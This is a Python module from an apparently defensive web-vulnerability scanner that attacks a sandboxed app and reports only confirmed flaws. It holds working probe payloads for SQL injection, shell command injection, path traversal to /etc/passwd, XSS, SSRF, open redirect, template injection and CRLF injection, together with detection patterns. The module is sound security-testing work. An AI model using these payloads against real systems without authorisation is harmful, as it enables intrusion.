"""Live attacks against the sandboxed app, reported only when they demonstrably work.

Endpoints and their parameters come from the route discovery in
``tessera.triage.surface``. For every parameter each enabled attack kind sends
a few crafted requests to the running sandbox copy of the app. Nothing is
reported on suspicion: a finding needs a response (or a canary hit) that can
only be explained by the attack succeeding, and it carries those requests and
responses as its proof.
"""

from __future__ import annotations

import re
import secrets
import time
from dataclasses import dataclass, field
from pathlib import Path
from typing import Callable
from urllib.error import HTTPError
from urllib.parse import urlencode
from urllib.request import Request, urlopen

from tessera.pipeline.tools import ScannerFinding
from tessera.sandbox.canary import Canary
from tessera.triage.evidence import read_snippet
from tessera.triage.paths import find_handler_sink, python_attack_path
from tessera.triage.surface import Endpoint, discover_endpoints

EXCERPT = 300
MAX_REQUESTS = 400
MAX_REQUESTS_FULL = 1600

_TOOL = "tessera-attack"
_USER_AGENT = "Tessera-attack/1.0"
_BODY_METHODS = frozenset({"POST", "PUT", "PATCH"})
_READ_LIMIT = 200_000
_EXCERPT_LEAD = 80
_HANDLER_SNIPPET_LINES = 6
_RULE_ID = re.compile(r"tessera-attack-(\w+):(.+)$")
_NUMERIC_PARAM = re.compile(r"id$|^id|num|page|count|limit", re.IGNORECASE)
_PASSWD_LINE = re.compile(r"root:[x*]?:0:0:")
# Only messages a database produces. Shell errors such as "Unterminated quoted
# string" look similar and must not count as SQL errors.
_DATABASE_ERROR = re.compile(
    "|".join(
        (
            r"You have an error in your SQL syntax",
            r"sqlite3\.OperationalError",
            r"SQLSTATE\[",
            r"syntax error at or near",
            r"unterminated quoted string at or near",
            r"ORA-\d{5}",
            r"psycopg2?\.errors",
            r"near \"[^\"]*\": syntax error",
            r"unrecognized token: \"",
            r"Microsoft OLE DB Provider for SQL Server",
            r"Unclosed quotation mark",
        )
    ),
    re.IGNORECASE,
)


# --- result types -----------------------------------------------------------


@dataclass
class HttpResult:
    """What came back for one request. ``status`` 0 means no HTTP response at all."""

    status: int
    body: str
    content_type: str = ""
    elapsed: float = 0.0
    headers: dict[str, str] = field(default_factory=dict)


Sender = Callable[[str, str, dict[str, str]], HttpResult]


@dataclass
class Attempt:
    """One attack kind tried on one parameter, and whether it worked."""

    attack_class: str
    route: str
    param: str
    success: bool

    @property
    def key(self) -> str:
        return attack_key(self.attack_class, self.route, self.param)


@dataclass
class AttackReport:
    findings: list[ScannerFinding] = field(default_factory=list)
    attempts: list[Attempt] = field(default_factory=list)
    endpoints: int = 0
    requests: int = 0


def attack_key(attack_class: str, route: str, param: str) -> str:
    """Identity of an attempt, used to match replays with earlier findings."""
    return "|".join((attack_class, route, param))


def rule_id_for(attack_class: str, param: str) -> str:
    return f"{_TOOL}-{attack_class}:{param}"


def parse_rule_id(rule_id: str) -> tuple[str, str] | None:
    """Inverse of rule_id_for(): (attack class, parameter), or None for other rules."""
    parsed = _RULE_ID.match(rule_id or "")
    return None if parsed is None else (parsed[1], parsed[2])


# --- HTTP -------------------------------------------------------------------


def http_request(method: str, url: str, params: dict[str, str], timeout: float = 8.0) -> HttpResult:
    """Send ``params`` as a form body for POST/PUT/PATCH and as a GET query otherwise.

    Never raises: HTTP error statuses are returned like any response, and a
    connection failure is returned as status 0.
    """
    encoded = urlencode(params)
    if method in _BODY_METHODS:
        outgoing = Request(
            url,
            data=encoded.encode(),
            method=method,
            headers={
                "Content-Type": "application/x-www-form-urlencoded",
                "User-Agent": _USER_AGENT,
            },
        )
    else:
        target = f"{url}?{encoded}" if encoded else url
        outgoing = Request(target, method="GET", headers={"User-Agent": _USER_AGENT})

    sent_at = time.monotonic()
    try:
        with urlopen(outgoing, timeout=timeout) as reply:
            return _as_result(reply.status, reply.read(_READ_LIMIT), reply.headers, sent_at)
    except HTTPError as exc:
        payload = exc.read(_READ_LIMIT) if exc.fp else b""
        return _as_result(exc.code, payload, exc.headers, sent_at)
    except Exception:  # noqa: BLE001
        return HttpResult(0, "", "", time.monotonic() - sent_at, {})


def _as_result(status: int, payload: bytes, raw_headers, sent_at: float) -> HttpResult:
    lowered = {name.lower(): value for name, value in raw_headers.items()} if raw_headers else {}
    return HttpResult(
        status,
        payload.decode("utf-8", errors="replace"),
        raw_headers.get("Content-Type", "") if raw_headers else "",
        time.monotonic() - sent_at,
        lowered,
    )


# --- text helpers -----------------------------------------------------------


def _squash(text: str) -> str:
    return " ".join(text.split())


def _similar(a: str, b: str) -> bool:
    """True when two bodies are equal once whitespace differences are ignored."""
    return _squash(a) == _squash(b)


def _excerpt(body: str, needle: str | None = None) -> str:
    """A short single-line quote of ``body``, positioned around ``needle`` when present."""
    flat = _squash(body)
    found_at = flat.find(needle) if needle else -1
    if found_at < 0:
        return flat[:EXCERPT]
    begin = max(0, found_at - _EXCERPT_LEAD)
    window = flat[begin : begin + EXCERPT]
    return f"…{window}" if begin else window


def _harmless_value(param: str) -> str:
    """A normal-looking value for a parameter: a number when the name suggests one."""
    return "1" if _NUMERIC_PARAM.search(param) else "tessera"


def _token() -> str:
    return f"tessera-{secrets.token_hex(4)}"


# --- one parameter under attack ---------------------------------------------


@dataclass
class _Exchange:
    """A request as shown in the proof, together with its response."""

    request: str
    result: HttpResult

    def step(self, label: str, near: str | None = None, *, response: str | None = None) -> dict:
        shown = _excerpt(self.result.body, near) if response is None else response
        return {
            "label": label,
            "request": self.request,
            "status": self.result.status,
            "response": shown,
        }


@dataclass
class _Session:
    """Sends requests to the app and counts them against the request budget."""

    base_url: str
    transport: Sender
    canary: Canary | None
    sent: int = 0

    def exchange(self, endpoint: Endpoint, params: dict[str, str]) -> _Exchange:
        self.sent += 1
        result = self.transport(endpoint.method, f"{self.base_url}{endpoint.route}", params)
        form = urlencode(params)
        if endpoint.method in _BODY_METHODS:
            shown = f"{endpoint.method} {endpoint.route}  body: {form}"
        else:
            shown = f"GET {endpoint.route}?{form}"
        return _Exchange(shown, result)


@dataclass
class _Target:
    """One parameter of one endpoint; every other parameter keeps a harmless value."""

    session: _Session
    endpoint: Endpoint
    param: str
    harmless: dict[str, str]

    @property
    def normal_value(self) -> str:
        return self.harmless[self.param]

    def normal(self) -> _Exchange:
        return self.session.exchange(self.endpoint, self.harmless)

    def inject(self, value: str) -> _Exchange:
        return self.session.exchange(self.endpoint, {**self.harmless, self.param: value})


def _proof(technique: str, conclusion: str, *steps: dict) -> dict:
    return {"technique": technique, "conclusion": conclusion, "steps": list(steps)}


# --- the attacks ------------------------------------------------------------
# Each takes a _Target and returns the proof when the attack worked, else None.


def _sql_injection(target: _Target) -> dict | None:
    usual = target.normal()
    condition_pairs = ((" AND 1=1", " AND 1=2"), ("' AND '1'='1", "' AND '1'='2"))
    for always_true, always_false in condition_pairs:
        kept = target.inject(target.normal_value + always_true)
        broken = target.inject(target.normal_value + always_false)
        true_matches_usual = (
            kept.result.status
            and kept.result.status == usual.result.status
            and _similar(kept.result.body, usual.result.body)
        )
        false_differs = broken.result.status != kept.result.status or not _similar(
            broken.result.body, kept.result.body
        )
        if true_matches_usual and false_differs:
            return _proof(
                "Boolean-based SQL injection",
                "An always-true condition returned the normal result and an always-false "
                "condition changed it, so the input is executed as SQL.",
                usual.step("Normal request"),
                kept.step("Always-true payload"),
                broken.step("Always-false payload"),
            )

    quoted = target.inject(target.normal_value + "'")
    database_error = _DATABASE_ERROR.search(quoted.result.body)
    if database_error is None or _DATABASE_ERROR.search(usual.result.body):
        return None
    return _proof(
        "Error-based SQL injection",
        "A single quote broke the SQL query and the database error was returned.",
        quoted.step("Quote payload", database_error[0]),
    )


def _command_injection(target: _Target) -> dict | None:
    marker = f"Tessera{secrets.token_hex(3)}"
    # The shell turns $((40+2)) into 42; plain reflection of the payload does not.
    evaluated = f"{marker}42"
    for separator in (";", "|", "&&", "\n"):
        tried = target.inject(f"{target.normal_value}{separator}echo {marker}$((40+2))")
        if evaluated in tried.result.body:
            return _proof(
                "OS command injection",
                f"The shell evaluated $((40+2)) and printed {evaluated}, "
                "so the input runs as a shell command.",
                tried.step("Shell payload", evaluated),
            )
    return None


def _reflected_xss(target: _Target) -> dict | None:
    tag = f"<tessera{secrets.token_hex(3)} data-x=1>"
    tried = target.inject(tag)
    reply = tried.result
    if tag not in reply.body:
        return None
    served_as_html = (
        not reply.content_type
        or "html" in reply.content_type.lower()
        or "<html" in reply.body.lower()
    )
    if not served_as_html:
        return None
    return _proof(
        "Reflected cross-site scripting",
        "An HTML tag sent in the request came back unescaped in the page, "
        "so an attacker can inject script.",
        tried.step("HTML payload", tag),
    )


def _path_traversal(target: _Target) -> dict | None:
    for file_path in ("../../../../../../../../etc/passwd", "/etc/passwd"):
        tried = target.inject(file_path)
        leaked = _PASSWD_LINE.search(tried.result.body)
        if leaked:
            return _proof(
                "Path traversal",
                "The app returned the server's /etc/passwd file.",
                tried.step("Traversal payload", leaked[0]),
            )
    return None


def _request_forgery(target: _Target) -> dict | None:
    canary = target.session.canary
    if canary is None:
        return None
    token = _token()
    tried = target.inject(f"{canary.base_url}/{token}")
    time.sleep(0.3)  # let the app's outbound request reach the canary
    received = canary.was_hit(token)
    if not received:
        return None
    return _proof(
        "Server-side request forgery",
        "The app made an HTTP request to Tessera's canary server inside the sandbox, "
        "using a URL supplied by the attacker.",
        tried.step("Canary URL payload"),
        {
            "label": "Canary received",
            "request": f"{received.get('method', 'GET')} {received.get('path', '')}",
            "status": 200,
            "response": f"User-Agent: {received.get('ua', '')}",
        },
    )


def _open_redirect(target: _Target) -> dict | None:
    token = _token()
    for foreign_url in (f"https://tessera.example/{token}", f"//tessera.example/{token}"):
        tried = target.inject(foreign_url)
        destination = tried.result.headers.get("location", "")
        if token in destination and 300 <= tried.result.status < 400:
            return _proof(
                "Open redirect",
                "The app redirected to an attacker-supplied host instead of a fixed local route.",
                tried.step(
                    "External redirect payload", response=f"Location: {destination[:EXCERPT]}"
                ),
            )
    return None


def _template_injection(target: _Target) -> dict | None:
    # Two primes: their product is very unlikely to appear in a page by chance.
    a, b = 7919, 104729
    answer = str(a * b)
    usual = target.normal()
    for expression in (f"{{{{{a}*{b}}}}}", f"${{{a}*{b}}}", f"<%= {a}*{b} %>"):
        tried = target.inject(expression)
        if answer in tried.result.body and answer not in usual.result.body:
            return _proof(
                "Server-side template injection",
                f"The server evaluated the expression {a}*{b} and returned {answer}, "
                "so request input reaches a template engine as code.",
                tried.step("Template expression", answer),
            )
    return None


def _header_injection(target: _Target) -> dict | None:
    token = _token()
    injected_header = f"X-Tessera-Probe: {token}"
    tried = target.inject(f"{target.normal_value}\r\n{injected_header}")
    if tried.result.headers.get("x-tessera-probe") != token:
        return None
    return _proof(
        "CRLF injection (response splitting)",
        "A carriage return and line feed in the parameter added an "
        "attacker-controlled response header.",
        tried.step("CRLF payload", response=injected_header),
    )


@dataclass(frozen=True)
class _AttackKind:
    """How one attack kind is run and how a success is reported."""

    run: Callable[[_Target], dict | None]
    title: str
    severity: str
    cwe: str
    owasp: str
    remediation: str


_KINDS: dict[str, _AttackKind] = {
    "sqli": _AttackKind(
        _sql_injection,
        "SQL injection confirmed",
        "critical",
        "CWE-89",
        "A03:2021",
        "Use parameterized queries and never interpolate request data into SQL strings.",
    ),
    "cmdi": _AttackKind(
        _command_injection,
        "Command injection confirmed",
        "critical",
        "CWE-78",
        "A03:2021",
        "Do not pass user input to a shell. Use an argument list without shell=True "
        "and validate input against an allowlist.",
    ),
    "xss": _AttackKind(
        _reflected_xss,
        "Reflected XSS confirmed",
        "medium",
        "CWE-79",
        "A03:2021",
        "Escape user input when rendering HTML; never mark it safe. "
        "Add a Content-Security-Policy.",
    ),
    "traversal": _AttackKind(
        _path_traversal,
        "Path traversal confirmed",
        "high",
        "CWE-22",
        "A01:2021",
        "Resolve the requested path and ensure it stays inside an allowed directory.",
    ),
    "ssrf": _AttackKind(
        _request_forgery,
        "Server-side request forgery confirmed",
        "high",
        "CWE-918",
        "A10:2021",
        "Validate outbound URLs against an allowlist and block internal and private addresses.",
    ),
    "open_redirect": _AttackKind(
        _open_redirect,
        "Open redirect confirmed",
        "medium",
        "CWE-601",
        "A01:2021",
        "Only redirect to a fixed allowlist of paths, or require an internal route "
        "identifier instead of a URL.",
    ),
    "ssti": _AttackKind(
        _template_injection,
        "Server-side template injection confirmed",
        "critical",
        "CWE-1336",
        "A03:2021",
        "Never render user input as a template. Pass it as data to a fixed template "
        "and escape it for the output context.",
    ),
    "crlf": _AttackKind(
        _header_injection,
        "CRLF injection confirmed",
        "medium",
        "CWE-93",
        "A03:2021",
        "Reject CR and LF in header-bound values, and never write request data into "
        "response headers unencoded.",
    ),
}
ALL_CLASSES = tuple(_KINDS)


# --- driver -----------------------------------------------------------------


def run_attacks(
    root: Path,
    base_url: str,
    classes: tuple[str, ...] = ALL_CLASSES,
    canary: Canary | None = None,
    send: Sender = http_request,
    endpoints: list[Endpoint] | None = None,
) -> AttackReport:
    """Try every requested attack kind on every parameter of every endpoint.

    Endpoints with path parameters or without parameters are skipped. Once the
    request budget is used up no further attempts are started. Unknown names in
    ``classes`` are ignored.
    """
    surface = discover_endpoints(root) if endpoints is None else endpoints
    session = _Session(base_url.rstrip("/"), send, canary)
    budget = MAX_REQUESTS if len(classes) < 5 else MAX_REQUESTS_FULL
    report = AttackReport(endpoints=len(surface))

    for target, attack_class in _plan(session, surface, classes):
        if session.sent >= budget:
            break
        kind = _KINDS[attack_class]
        proof = kind.run(target)
        worked = proof is not None
        report.attempts.append(Attempt(attack_class, target.endpoint.route, target.param, worked))
        if worked:
            report.findings.append(_finding(root, target, attack_class, kind, proof))

    report.requests = session.sent
    return report


def _plan(session: _Session, surface: list[Endpoint], classes: tuple[str, ...]):
    """Yield (target, attack class) in order: endpoint, then parameter, then class."""
    known = [name for name in classes if name in _KINDS]
    for endpoint in surface:
        if endpoint.has_path_params or not endpoint.params:
            continue
        harmless = {name: _harmless_value(name) for name in endpoint.params}
        for param in endpoint.params:
            target = _Target(session, endpoint, param, harmless)
            for attack_class in known:
                yield target, attack_class


def _finding(
    root: Path, target: _Target, attack_class: str, kind: _AttackKind, proof: dict
) -> ScannerFinding:
    endpoint = target.endpoint
    where = f"{endpoint.method} {endpoint.route}"
    snippet, data_flow = _source_evidence(root, endpoint, attack_class)
    return ScannerFinding(
        tool=_TOOL,
        rule_id=rule_id_for(attack_class, target.param),
        title=f"{kind.title} on {where}",
        description=proof["conclusion"],
        severity=kind.severity,
        confidence="high",
        file_path=endpoint.route,
        evidence=proof["steps"][-1]["request"],
        cwe=kind.cwe,
        owasp_category=kind.owasp,
        remediation=kind.remediation,
        code_snippet=snippet,
        attack_path=data_flow,
        proof={**proof, "endpoint": where, "parameter": target.param},
    )


def _source_evidence(
    root: Path, endpoint: Endpoint, attack_class: str
) -> tuple[dict | None, list | None]:
    """Code to show with the finding.

    For Python handlers with a recognisable sink this is the sink line plus the
    path from the request to it. Otherwise it is the start of the handler.
    """
    sink_line = None
    if endpoint.language == "python":
        sink_line = find_handler_sink(root, endpoint.file, endpoint.line, attack_class)
    if sink_line is None:
        handler_end = endpoint.line + _HANDLER_SNIPPET_LINES
        return read_snippet(root, endpoint.file, endpoint.line, handler_end), None
    sink_code = read_snippet(root, endpoint.file, sink_line)
    return sink_code, python_attack_path(root, endpoint.file, sink_line)
